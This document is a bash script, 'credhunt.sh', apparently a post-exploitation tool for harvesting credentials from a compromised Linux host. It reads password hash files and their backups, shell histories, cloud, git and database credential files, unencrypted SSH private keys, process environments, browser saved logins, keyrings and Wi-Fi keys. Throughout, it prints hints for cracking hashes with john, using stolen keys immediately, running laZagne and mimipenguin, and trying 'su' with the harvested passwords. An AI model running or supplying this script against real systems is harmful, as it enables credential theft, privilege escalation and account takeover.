#!/usr/bin/env bash
# credhunt.sh v2 - read-only credential enumeration for Linux hosts
# Usage: ./credhunt.sh [-q|-f] [-o outfile]
#   -q  quick mode (default) - seconds, no full filesystem walks
#   -f  full mode            - adds whole-filesystem sweeps, takes minutes
#   -o  also write output to a file

MODE=quick; OUT=""
while getopts "qfo:h" opt; do
  case $opt in
    q) MODE=quick ;;
    f) MODE=full ;;
    o) OUT="$OPTARG" ;;
    h) sed -n '2,7p' "$0"; exit 0 ;;
    *) echo "bad flag; -h for help" >&2; exit 1 ;;
  esac
done
[ -n "$OUT" ] && exec > >(tee "$OUT") 2>&1

ME=$(id -un 2>/dev/null); AMROOT=0; [ "$(id -u)" -eq 0 ] && AMROOT=1
PRUNE='/proc\|/sys\|/dev\|/snap\|/usr/share\|/usr/src\|/usr/lib\|/var/lib/dpkg\|/var/cache\|fonts'
PATTERN='pass(word|wd)?|secret|token|api[_-]?key|credential|BEGIN [A-Z ]*PRIVATE KEY|passphrase'
MAX=40
hr()  { printf '\n\033[1;36m== %s\033[0m\n' "$*"; }
sub() { printf '\n\033[1;33m-- %s\033[0m\n' "$*"; }
note(){ printf '   \033[0;90m%s\033[0m\n' "$*"; }
win() { printf '   \033[1;32m[!] %s\033[0m\n' "$*"; }
cap() { head -n "$MAX"; }

hr "HOST & IDENTITY"
id; note "host: $(hostname 2>/dev/null)  user: $ME  root: $AMROOT  mode: $MODE"
grep -E '^(NAME|VERSION)=' /etc/os-release 2>/dev/null
sub "interactive users"; grep -vE 'nologin|/bin/false|/bin/sync' /etc/passwd 2>/dev/null
sub "home directories"; ls -la /home/ 2>/dev/null

sub "groups worth having"
for g in shadow adm sudo wheel docker lxd lxc disk adm sys root video; do
  id -nG 2>/dev/null | tr ' ' '\n' | grep -qx "$g" && case $g in
    shadow) win "in group 'shadow' -> you can read /etc/shadow directly" ;;
    adm)    win "in group 'adm' -> you can read /var/log" ;;
    disk)   win "in group 'disk' -> raw device access, read any file via debugfs" ;;
    docker|lxd|lxc) win "in group '$g' -> container escape to root is documented" ;;
    sudo|wheel) win "in group '$g' -> sudo available" ;;
  esac
done

sub "who is logged in now  (memory-scrape viability)"
who 2>/dev/null; w 2>/dev/null | cap; last -n 10 2>/dev/null

sub "sudo rights  <<< READ THIS FIRST"
sudo -n -l 2>/dev/null || note "no passwordless sudo, or sudo would prompt"
ls -la /etc/sudoers.d/ 2>/dev/null; cat /etc/sudoers.d/* 2>/dev/null | cap

hr "PHASE 1 - INSTANT WINS"
sub "can you read the hash stores directly?"
[ -r /etc/shadow ] && win "/etc/shadow IS READABLE -> unshadow + john now"
for f in /var/backups/shadow.bak /var/backups/passwd.bak /var/backups/group.bak \
         /var/backups/gshadow.bak /etc/shadow- /etc/passwd-; do
  [ -r "$f" ] && win "READABLE BACKUP: $f"
done
[ -r /etc/security/opasswd ] && win "/etc/security/opasswd readable -> old hashes + reuse patterns"

sub "capabilities granting arbitrary file read"
getcap -r / 2>/dev/null | grep -E 'dac_read_search|dac_override|setuid|sys_admin' | cap

hr "PHASE 2 - HISTORY & SHELL STATE"
for f in /home/*/.*history /home/*/.*_history /root/.*history "$HOME"/.*history \
         /home/*/.viminfo /home/*/.lesshst /root/.viminfo; do
  [ -r "$f" ] || continue
  sub "$f"; grep -vE '^\s*$' "$f" 2>/dev/null | tail -n 20
done
sub "credential-shaped lines across all history"
grep -hiE "$PATTERN|mysql -u|psql |curl -u|sshpass|wget --password|-p[A-Za-z0-9]" \
  /home/*/.*history /home/*/.*_history /root/.*history 2>/dev/null | sort -u | cap
sub "shell rc files"
grep -hiE "$PATTERN|export " /home/*/.bashrc /home/*/.profile /home/*/.bash_profile \
  /home/*/.zshrc 2>/dev/null | grep -viE 'PATH=|PS1|LS_COLORS' | cap

hr "PHASE 3 - READABLE FILES IN OTHER HOMES"
note "-readable is evaluated as $ME"
[ "$AMROOT" -eq 1 ] && note "as root this matches everything - filter manually"
find /home /root -type f -readable 2>/dev/null | grep -v "$PRUNE" \
  | grep -vE '\.cache/|\.local/share/(Trash|recently)|\.mozilla/.*(cache|startup)|\.fontconfig' | cap

sub "plaintext-by-design credential files"
for f in /home/*/.netrc /home/*/.pgpass /home/*/.my.cnf /home/*/.git-credentials \
         /home/*/.gitconfig /home/*/.aws/credentials /home/*/.docker/config.json \
         /home/*/.kube/config /home/*/.rclone.conf /home/*/.s3cfg \
         /root/.netrc /root/.pgpass /root/.my.cnf /root/.aws/credentials; do
  [ -r "$f" ] && { win "$f"; cat "$f" 2>/dev/null | cap; }
done

sub "git repo configs (remote URLs can embed credentials)"
find /home /opt /srv /var/www -maxdepth 5 -name config -path '*/.git/*' -readable 2>/dev/null \
  | while read -r g; do grep -Hi 'url\|password' "$g" 2>/dev/null; done | cap

sub "mail spools"
ls -la /var/mail/ /var/spool/mail/ 2>/dev/null
grep -rhiE "$PATTERN" /var/mail/ /var/spool/mail/ 2>/dev/null | cap

hr "PHASE 4 - SSH MATERIAL"
find /home /root /etc/ssh /opt /srv -type f \
  \( -name 'id_*' -o -name '*.pem' -o -name '*.key' -o -name 'authorized_keys' \
     -o -name 'known_hosts' \) -readable 2>/dev/null | cap
sub "private keys you can read"
for k in /home/*/.ssh/id_* /root/.ssh/id_* /home/*/*.pem /tmp/*.pem; do
  case "$k" in *.pub) continue ;; esac
  [ -r "$k" ] || continue
  head -1 "$k" 2>/dev/null | grep -q 'PRIVATE KEY' || continue
  if grep -q 'ENCRYPTED\|DEK-Info' "$k" 2>/dev/null; then
    win "$k  ENCRYPTED -> ssh2john $k > h; john h"
  else
    win "$k  UNENCRYPTED -> chmod 600 and use it now"
  fi
done
sub "ssh client config / known hosts (where this box reaches)"
cat /home/*/.ssh/config 2>/dev/null | cap

hr "PHASE 5 - CRON & TIMERS"
grep -vE '^\s*#|^\s*$' /etc/crontab 2>/dev/null
for f in /etc/cron.d/*; do [ -r "$f" ] && { echo "=== $f"; grep -vE '^\s*#|^\s*$' "$f"; }; done
ls -la /etc/cron.daily/ /etc/cron.hourly/ /etc/cron.weekly/ /etc/cron.monthly/ 2>/dev/null | cap
crontab -l 2>/dev/null; ls -la /var/spool/cron/crontabs/ 2>/dev/null
systemctl list-timers --all --no-pager 2>/dev/null | cap

hr "PHASE 6 - PROCESSES & ENVIRONMENTS"
sub "credential-shaped command lines"
ps auxww 2>/dev/null | grep -iE "$PATTERN|[-]p[[:space:]]*[^ -]" | grep -v grep | cap
sub "process environments you can read"
for e in /proc/[0-9]*/environ; do
  [ -r "$e" ] || continue
  tr '\0' '\n' < "$e" 2>/dev/null | grep -iE "$PATTERN" | sed "s|^|${e%/environ}: |"
done 2>/dev/null | sort -u | cap
sub "tmux / screen sessions (hijackable)"
ls -la /tmp/tmux-* /var/run/screen/ 2>/dev/null; tmux ls 2>/dev/null; screen -ls 2>/dev/null

hr "PHASE 7 - APPLICATION CREDENTIAL STORES"
sub "firefox"
for p in /home/*/.mozilla/firefox/*default*/; do
  [ -d "$p" ] || continue
  if [ -r "$p/logins.json" ] && [ -r "$p/key4.db" ]; then
    n=$(grep -o '"hostname"' "$p/logins.json" 2>/dev/null | wc -l)
    win "READABLE: $p ($n saved logins) -> firefox_decrypt.py '$p'"
  else note "not readable: $p"; fi
done
sub "chromium / chrome"; ls -la /home/*/.config/google-chrome/Default/ /home/*/.config/chromium/Default/ 2>/dev/null | cap
sub "keyrings"
for k in /home/*/.local/share/keyrings/*.keyring; do
  [ -r "$k" ] && win "READABLE: $k -> keyring2john $k > h; john --format=keyring h"
done
ls -la /home/*/.kde/share/apps/kwallet/ 2>/dev/null
sub "wifi credentials"
grep -rhiE 'psk=|password=' /etc/NetworkManager/system-connections/ /etc/wpa_supplicant/ 2>/dev/null | cap
[ -r /etc/NetworkManager/system-connections ] || note "NetworkManager dir not readable (needs root)"
sub "mounts and their credential files"
grep -vE '^\s*#|^\s*$' /etc/fstab 2>/dev/null
grep -oE 'credentials=[^ ,]+' /etc/fstab 2>/dev/null | cut -d= -f2 \
  | while read -r c; do [ -r "$c" ] && { win "$c"; cat "$c"; }; done
sub "web roots and app configs"
ls -la /var/www/ /srv/ /opt/ 2>/dev/null | cap
find /var/www /srv /opt -maxdepth 4 -type f \
  \( -name '.env' -o -name 'wp-config.php' -o -name 'config.php' -o -name 'settings.py' \
     -o -name 'application*.properties' -o -name 'web.config' -o -name 'database.yml' \) \
  -readable 2>/dev/null | cap

hr "PHASE 8 - TARGETED GREP"
grep -rniE --binary-files=without-match "$PATTERN" /etc /opt /srv /var/www /home /tmp 2>/dev/null \
  | grep -vE '^[^:]+:[0-9]+:\s*[#;]' | grep -v "$PRUNE" \
  | grep -vE '\.cache/|password-store|PASSWD_|pam_|passwd\.5|\.mo:|\.po:' | cap

hr "PHASE 9 - LOGS"
grep -rhiE "COMMAND=|password|new user|authentication failure" \
  /var/log/auth.log /var/log/secure /var/log/syslog /var/log/messages 2>/dev/null | sort -u | cap

if [ "$MODE" = full ]; then
hr "PHASE 10 - FULL FILESYSTEM SWEEPS (slow)"
  sub "configs";   for l in .conf .config .cnf .ini .yaml .yml .env; do find / -name "*$l" -readable 2>/dev/null | grep -v "$PRUNE"; done | cap
  sub "scripts";   for l in .sh .py .pl .php .rb .js; do find / -name "*$l" -readable 2>/dev/null | grep -v "$PRUNE"; done | cap
  sub "notes";     find /home /opt /srv /tmp /var/tmp -type f \( -name '*.txt' -o -name '*.md' -o ! -name '*.*' \) -readable 2>/dev/null | grep -v "$PRUNE" | cap
  sub "databases"; for l in .db .sqlite .sqlite3 .sql .kdbx; do find / -name "*$l" -readable 2>/dev/null | grep -v "$PRUNE"; done | cap
  sub "backups";   find / -type f \( -name '*.bak' -o -name '*~' -o -name '*.old' -o -name '*.save' -o -name '*.orig' -o -name '*.swp' \) -readable 2>/dev/null | grep -v "$PRUNE" | cap
fi

if [ "$AMROOT" -eq 1 ]; then
hr "PHASE 11 - ROOT ONLY"
  sub "shadow hashes"; grep -vE ':[*!]+:' /etc/shadow 2>/dev/null | cap
  note "unshadow /etc/passwd /etc/shadow > h ; john --single h ; john --wordlist=rockyou.txt h"
  sub "opasswd"; cat /etc/security/opasswd 2>/dev/null
  note "also run: laZagne.py all   and   mimipenguin.py"
else
hr "PHASE 11 - SKIPPED (not root)"
  note "as root additionally: /etc/shadow, /etc/security/opasswd, laZagne, mimipenguin"
fi

hr "DONE"
note "next: su - <user> with every candidate, and try season/year variants"
